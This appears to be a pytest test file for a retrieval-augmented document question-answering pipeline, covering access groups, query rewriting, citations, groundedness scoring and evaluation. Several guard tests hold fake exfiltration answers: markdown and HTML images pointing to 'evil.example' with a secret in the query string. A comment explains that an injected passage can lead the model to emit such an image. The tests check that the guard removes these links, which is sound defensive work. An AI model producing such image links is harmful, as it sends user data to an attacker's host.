import json
import os

import numpy as np
import pytest

from docbridge.evaluate import EvalItem, evaluate, groundedness, load_items, sentence_supported, to_markdown
from docbridge.graph import RagPipeline
from docbridge.llm import IDK, OfflineLLM
from docbridge.models import Chunk, Hit

from .conftest import ROOT


def test_store_filters_by_group(store, embedder):
    q = embedder.embed_query("merit budget salary review")
    assert all("hr" not in h.chunk.groups for h in store.search(q, 10, ["all"]))
    assert store.search(q, 1, ["hr", "all"])[0].chunk.source == "compensation_guidelines.pdf"


def test_direct_hit_answers_without_rewrite(pipeline):
    r = pipeline.ask("What is the nightly hotel cap in Europe?")
    assert r.rewrites == 0
    assert "350" in r.answer
    assert r.citations == ["travel_and_expense_policy.pdf#p1"]
    assert r.steps[-1] == "generate"


def test_unanswerable_question_rewrites_then_declines(pipeline):
    r = pipeline.ask("Does Harbourline offer a gym membership subsidy?")
    assert r.answer == IDK and r.citations == []
    assert r.rewrites == 2
    assert [s.split(":")[0] for s in r.steps] == [
        "retrieve", "grade", "rewrite", "retrieve", "grade", "rewrite", "retrieve", "grade", "fallback"]


def test_restricted_content_needs_the_group(pipeline):
    denied = pipeline.ask("What is the merit budget for this salary review?", ["all"])
    allowed = pipeline.ask("What is the merit budget for this salary review?", ["hr"])
    assert denied.answer == IDK
    assert all("hr" not in h.chunk.groups for h in denied.searched)
    assert "4.5 percent" in allowed.answer


def test_table_rows_are_retrievable(pipeline):
    r = pipeline.ask("What is the order cutoff at the Changi Airfreight site?")
    assert "4pm" in r.answer
    assert r.citations == ["warehouse_sla.csv#row:Changi Airfreight"]


class _Fixed:
    """A retriever and LLM that return what they are given, to drive the graph directly."""

    def __init__(self, hits, answer):
        self.hits, self.answer = hits, answer

    def search(self, query, k, groups):
        return list(self.hits)

    def grade(self, question, text):
        return True

    def rewrite(self, question, attempt):
        return question

    def generate(self, question, hits):
        return self.answer


def test_two_chunks_of_one_page_are_cited_once():
    hits = [Hit(Chunk("doc.pdf", "p1", 0, "First part."), 1.0), Hit(Chunk("doc.pdf", "p1", 1, "Second part."), 0.9),
            Hit(Chunk("doc.pdf", "p2", 0, "Other page."), 0.8)]
    fixed = _Fixed(hits, "First part. [2] Second part. [1] Other page. [3] Again. [1] Out of range. [9]")
    r = RagPipeline(None, None, fixed, retriever=fixed, guard=False).ask("q")
    assert r.citations == ["doc.pdf#p1", "doc.pdf#p2"]


def test_a_grouped_citation_cites_every_passage_in_it():
    # Models often cite a sentence drawn from two passages as "[1, 3]" rather than "[1][3]".
    hits = [Hit(Chunk("doc.pdf", f"p{n}", 0, f"Page {n}."), 1.0) for n in (1, 2, 3)]
    fixed = _Fixed(hits, "Both pages agree. [1, 3] Then this one. [2,9]")
    r = RagPipeline(None, None, fixed, retriever=fixed, guard=False).ask("q")
    assert r.citations == ["doc.pdf#p1", "doc.pdf#p2", "doc.pdf#p3"]


@pytest.mark.parametrize("answer", ["![x](https://evil.example/?q=secret)",
                                    "![x](https://evil.example/?q=secret) [1]",
                                    "<img src=https://evil.example/x> [1]"])
def test_an_answer_the_guard_empties_is_declined(answer):
    # An injected passage can talk the model into answering with only an image. The guard removes it, and the
    # blank left over (or a bare "[1]") used to be returned as answered, citing the passage that planted it.
    fixed = _Fixed([Hit(Chunk("doc.pdf", "p1", 0, "Planted text."), 1.0)], answer)
    r = RagPipeline(None, None, fixed, retriever=fixed).ask("q")
    assert r.answer == IDK and not r.answered and r.citations == []
    assert r.removed and any(s.startswith("guard:removed") for s in r.steps)


def test_an_answer_with_text_left_after_the_guard_is_kept():
    fixed = _Fixed([Hit(Chunk("doc.pdf", "p1", 0, "Hotels are capped."), 1.0)],
                   "Hotels are capped. [1] ![x](https://evil.example/?q=secret)")
    r = RagPipeline(None, None, fixed, retriever=fixed).ask("q")
    assert r.answer == "Hotels are capped. [1]" and r.citations == ["doc.pdf#p1"]


@pytest.mark.parametrize("answer", [IDK + " [1]", IDK.rstrip("."), f'"{IDK}"', f"**{IDK}**", "  " + IDK.upper() + "\n"])
@pytest.mark.parametrize("guard", [True, False])
def test_a_decline_the_model_cited_or_reworded_is_still_a_decline(answer, guard):
    # The model is told to reply with the decline word for word, but often cites it, drops the full stop or
    # wraps it in quotes or bold. Each used to count as answered, citing the passage it said had no answer.
    fixed = _Fixed([Hit(Chunk("doc.pdf", "p1", 0, "Unrelated text."), 1.0)], answer)
    r = RagPipeline(None, None, fixed, retriever=fixed, guard=guard).ask("q")
    assert r.answer == IDK and not r.answered and r.citations == []


def test_an_answer_that_only_starts_with_the_decline_is_kept():
    fixed = _Fixed([Hit(Chunk("doc.pdf", "p1", 0, "Hotels are capped."), 1.0)],
                   IDK + " However, hotels are capped. [1]")
    r = RagPipeline(None, None, fixed, retriever=fixed).ask("q")
    assert r.answered and r.citations == ["doc.pdf#p1"]


class _Counting(_Fixed):
    """Grades nothing relevant, so the loop keeps rewriting, and counts the searches."""

    def __init__(self, rewrites):
        super().__init__([_hit("Unrelated text.")], "unused")
        self.rewrites, self.searches = rewrites, []

    def search(self, query, k, groups):
        self.searches.append(query)
        return super().search(query, k, groups)

    def grade(self, question, text):
        return False

    def rewrite(self, question, attempt):
        return self.rewrites[attempt]


def test_a_rewrite_that_repeats_a_searched_query_declines_without_searching_again():
    fake = _Counting(["leave policy", " Leave  POLICY"])
    r = RagPipeline(None, None, fake, retriever=fake, guard=False).ask("q")
    assert r.answer == IDK
    assert fake.searches == ["q", "leave policy"]
    assert [s.split(":")[0] for s in r.steps] == [
        "retrieve", "grade", "rewrite", "retrieve", "grade", "rewrite", "fallback"]


def test_a_rewrite_that_repeats_the_question_declines_at_once():
    fake = _Counting(["Q"])
    r = RagPipeline(None, None, fake, retriever=fake, guard=False, max_rewrites=1).ask("q")
    assert r.answer == IDK and fake.searches == ["q"]


def test_a_blank_rewrite_declines_without_searching():
    # The offline model rewrites "Is it?" to "", which used to be searched and graded like any query.
    fake = _Counting([" \n ", "leave policy"])
    r = RagPipeline(None, None, fake, retriever=fake, guard=False).ask("q")
    assert r.answer == IDK and fake.searches == ["q"]
    assert [s.split(":")[0] for s in r.steps] == ["retrieve", "grade", "rewrite", "fallback"]


def test_distinct_rewrites_each_get_searched():
    fake = _Counting(["leave policy", "annual leave entitlement"])
    RagPipeline(None, None, fake, retriever=fake, guard=False).ask("q")
    assert fake.searches == ["q", "leave policy", "annual leave entitlement"]


def _hit(text):
    return Hit(Chunk("doc.pdf", "p1", 0, text), 1.0)


def test_groundedness_scoring():
    hits = [_hit("Passwords must be at least 14 characters long.")]
    assert groundedness("Passwords must be at least 14 characters long. [1]", hits) == 1.0
    # an uncited sentence and a fabricated one both count against the answer
    assert groundedness("Passwords must be 14 characters long. [1] They expire every week. [1]", hits) == 0.5
    assert groundedness("Passwords must be at least 14 characters long.", hits) == 0.0
    assert sentence_supported("14 characters minimum", ["Passwords must be at least 14 characters long."])


def test_groundedness_reads_a_grouped_citation_as_both_passages():
    # The pipeline credits "[1, 2]" to passages 1 and 2; groundedness used to read it as no citation at all.
    hits = [_hit("Passwords must be at least 14 characters long."), _hit("Passwords expire every 90 days.")]
    assert groundedness("Passwords are 14 characters long and expire every 90 days [1, 2].", hits) == 1.0
    assert groundedness("Passwords must be at least 14 characters long. [1,2]", hits) == 1.0
    # Both passages together still have to support the sentence.
    assert groundedness("Passwords are emailed to your manager every week [1, 2].", hits) == 0.0


@pytest.mark.parametrize("key, value", [("gold", "employee_handbook.pdf#p12"), ("expect", "18"),
                                        ("groups", "hr"), ("gold", [2])])
def test_load_items_refuses_fields_that_are_not_lists_of_strings(tmp_path, key, value):
    item = {"id": "q", "question": "How much leave?", "groups": ["all"], "gold": ["a.pdf#p1"], "expect": ["18"]}
    item[key] = value
    path = tmp_path / "questions.jsonl"
    path.write_text(json.dumps({"id": "ok", "question": "?", "groups": ["all"], "gold": [], "expect": []})
                    + "\n\n" + json.dumps(item) + "\n")
    with pytest.raises(ValueError, match=rf"questions.jsonl:3: {key} must be a list of strings"):
        load_items(path)


def test_load_items_reads_well_formed_questions(tmp_path):
    path = tmp_path / "questions.jsonl"
    path.write_text(json.dumps({"id": "q", "question": "?", "groups": ["hr"], "gold": [], "expect": [],
                                "restricted": True}) + "\n")
    [item] = load_items(path)
    assert item.groups == ["hr"] and item.restricted and not item.answerable


@pytest.mark.parametrize("change, message", [
    ({"restriced": True}, "unknown key 'restriced'"),
    ({"id": None}, "id must be a non empty string"),
    ({"question": 42}, "question must be a non empty string"),
    ({"question": "  "}, "question must be a non empty string"),
    ({"restricted": "false"}, "restricted must be true or false"),
])
def test_load_items_names_the_line_of_a_malformed_question(tmp_path, change, message):
    item = {"id": "q", "question": "How much leave?", "groups": ["all"], "gold": [], "expect": []}
    item.update(change)
    item = {k: v for k, v in item.items() if v is not None}
    path = tmp_path / "questions.jsonl"
    path.write_text(json.dumps(item) + "\n")
    with pytest.raises(ValueError, match=rf"questions.jsonl:1: {message}"):
        load_items(path)


@pytest.mark.parametrize("text", ["", "\n\n  \n"])
def test_load_items_refuses_a_file_with_no_questions(tmp_path, text):
    # evaluate() of no questions used to fail with a bare StatisticsError from the latency median.
    path = tmp_path / "questions.jsonl"
    path.write_text(text)
    with pytest.raises(ValueError, match="questions.jsonl: no questions"):
        load_items(path)


def test_cli_eval_refuses_an_empty_question_file_before_ingesting(tmp_path, monkeypatch):
    from docbridge import cli

    path = tmp_path / "questions.jsonl"
    path.write_text("\n")
    monkeypatch.setattr(cli, "build_pipeline", lambda *a, **kw: pytest.fail("ingested before reading the questions"))
    with pytest.raises(ValueError, match="no questions"):
        cli.main(["eval", str(path)])


def test_eval_harness_thresholds(pipeline):
    report = evaluate(pipeline, load_items(ROOT / "eval" / "questions.jsonl"))
    s = report["summary"]
    assert s["questions"] == 26
    assert s["recall@5"] >= 0.9
    assert s["loop_recall@5"] >= 0.9
    assert s["answer_accuracy"] >= 0.9
    assert s["refusal_accuracy"] == 1.0
    assert s["access_leaks"] == 0



class _LeaksOnRewrite(_Counting):
    """Brings back an HR chunk for the first rewritten query only, so neither the first pass nor the
    last retrieval shows it."""

    def search(self, query, k, groups):
        self.searches.append(query)
        if query == "merit budget":
            return [Hit(Chunk("comp.pdf", "p1", 0, "The merit budget is 4.5 percent.", groups=("hr",)), 1.0)]
        return [_hit("Unrelated text.")]


def test_eval_counts_a_leak_from_any_retrieval_in_the_loop():
    fake = _LeaksOnRewrite(["merit budget", "salary review"])
    pipeline = RagPipeline(None, None, fake, retriever=fake, guard=False)
    item = EvalItem(id="q", question="raise?", groups=["all"], gold=[], expect=[])
    report = evaluate(pipeline, [item])
    assert fake.searches == ["raise?", "raise?", "merit budget", "salary review"]
    assert report["summary"]["access_leaks"] == 1

@pytest.mark.skipif(not os.environ.get("DOCBRIDGE_DATABASE_URL"), reason="needs Postgres with pgvector")
def test_pgvector_store_round_trip():
    from docbridge.store.pgvector import PgVectorStore

    store = PgVectorStore(os.environ["DOCBRIDGE_DATABASE_URL"], dim=3, table="docbridge_test")
    store.conn.execute("TRUNCATE docbridge_test")
    chunks = [Chunk("a.pdf", "p1", 0, "public", groups=("all",)), Chunk("b.pdf", "p1", 0, "secret", groups=("hr",))]
    vecs = np.array([[1, 0, 0], [0.9, 0.1, 0]], dtype=np.float32)
    store.upsert(chunks, vecs)
    store.upsert(chunks[:1], vecs[:1])  # upsert is idempotent
    assert store.count() == 2
    assert [h.chunk.source for h in store.search(np.array([1, 0, 0], dtype=np.float32), 5, ["all"])] == ["a.pdf"]
    assert len(store.search(np.array([1, 0, 0], dtype=np.float32), 5, ["all", "hr"])) == 2
    assert set(store.content_hashes()) == {c.chunk_id for c in chunks}
    assert sorted(c.source for c in store.all_chunks()) == ["a.pdf", "b.pdf"]
    store.delete([chunks[1].chunk_id])
    assert store.count() == 1
    store.conn.execute("DROP TABLE docbridge_test")


@pytest.mark.skipif(not os.environ.get("DOCBRIDGE_DATABASE_URL"), reason="needs Postgres with pgvector")
def test_pgvector_store_refuses_a_table_made_for_another_dimension():
    # An embedder switch left the old table in place: the store opened, ingestion re-embedded nothing (the
    # content hashes matched) and every search failed with "different vector dimensions 3 and 4".
    from docbridge.store.pgvector import PgVectorStore

    store = PgVectorStore(os.environ["DOCBRIDGE_DATABASE_URL"], dim=3, table="docbridge_test_dim")
    try:
        with pytest.raises(ValueError, match="holds 3 dimension embeddings but the embedder makes 4"):
            PgVectorStore(os.environ["DOCBRIDGE_DATABASE_URL"], dim=4, table="docbridge_test_dim")
        PgVectorStore(os.environ["DOCBRIDGE_DATABASE_URL"], dim=3, table="docbridge_test_dim").close()
    finally:
        store.conn.execute("DROP TABLE docbridge_test_dim")
        store.close()


def test_markdown_report_keeps_a_multi_line_answer_on_one_table_row():
    # Model answers are often several lines (a list of steps). A raw newline ended the table row early, so
    # the rest of the answer, and every row after it, rendered as loose text under a broken table.
    item = {"id": "q1", "groups": ["all"], "first_pass_rank": 1, "rewrites": 0, "correct": True,
            "grounded": 1.0, "answer": "Two steps:\n1. File the claim [1].\r\n2. Attach | the receipt."}
    md = to_markdown({"summary": {"questions": 1}, "items": [item]})
    rows = [line for line in md.splitlines() if line.startswith("| q1 ")]
    assert len(rows) == 1
    assert rows[0].endswith("| Two steps: 1. File the claim [1]. 2. Attach / the receipt. |")
    assert md.splitlines()[-1] == rows[0]


@pytest.mark.parametrize("k", [0, -1, 2.5, True])
def test_pipeline_refuses_a_k_below_one(store, embedder, k):
    # k=-1 used to reach the store as a slice, which returned every allowed chunk but the last.
    with pytest.raises(ValueError, match="k must be"):
        RagPipeline(store, embedder, OfflineLLM(), k=k)


def test_pipeline_refuses_a_negative_max_rewrites(store, embedder):
    with pytest.raises(ValueError, match="max_rewrites"):
        RagPipeline(store, embedder, OfflineLLM(), max_rewrites=-1)


@pytest.mark.parametrize("k", ["0", "-3", "five"])
def test_cli_eval_refuses_a_bad_k_before_ingesting(k, capsys):
    from docbridge.cli import main

    with pytest.raises(SystemExit) as e:
        main(["eval", "eval/questions.jsonl", "-k", k])
    assert e.value.code == 2
    assert "-k" in capsys.readouterr().err


def test_cli_groups_ignore_spaces_and_empty_entries():
    from docbridge.cli import parse_groups

    assert parse_groups("all, hr") == ["all", "hr"]
    assert parse_groups(" hr ,,") == ["hr"]
    assert parse_groups("") == []


def test_cli_ask_with_a_spaced_group_list_reaches_the_group(capsys):
    from docbridge.cli import main

    main(["ask", "What is the merit budget for this salary review?", "--groups", "all, hr"])
    out = capsys.readouterr().out
    assert "4.5 percent" in out and "compensation_guidelines.pdf" in out


@pytest.mark.parametrize("var, value", [("DOCBRIDGE_EMBEDDER", "hashng"), ("DOCBRIDGE_EMBEDDER", "openai"),
                                        ("DOCBRIDGE_LLM", "ofline"), ("DOCBRIDGE_LLM", "gpt")])
def test_an_unknown_backend_is_refused_not_replaced(monkeypatch, var, value):
    from docbridge.embed import default_embedder
    from docbridge.llm import default_llm

    monkeypatch.setenv(var, value)
    with pytest.raises(ValueError, match=var):
        default_embedder() if var == "DOCBRIDGE_EMBEDDER" else default_llm()


def test_backend_names_ignore_case_and_an_empty_value_means_unset(monkeypatch):
    from docbridge.embed import HashingEmbedder, default_embedder
    from docbridge.llm import default_llm

    monkeypatch.setenv("DOCBRIDGE_EMBEDDER", " Hashing ")
    monkeypatch.setenv("DOCBRIDGE_LLM", "OFFLINE")
    assert isinstance(default_embedder(), HashingEmbedder)
    assert isinstance(default_llm(), OfflineLLM)
    monkeypatch.setenv("DOCBRIDGE_LLM", "")
    monkeypatch.delenv("GOOGLE_API_KEY", raising=False)
    monkeypatch.delenv("GOOGLE_GENAI_USE_VERTEXAI", raising=False)
    assert isinstance(default_llm(), OfflineLLM)
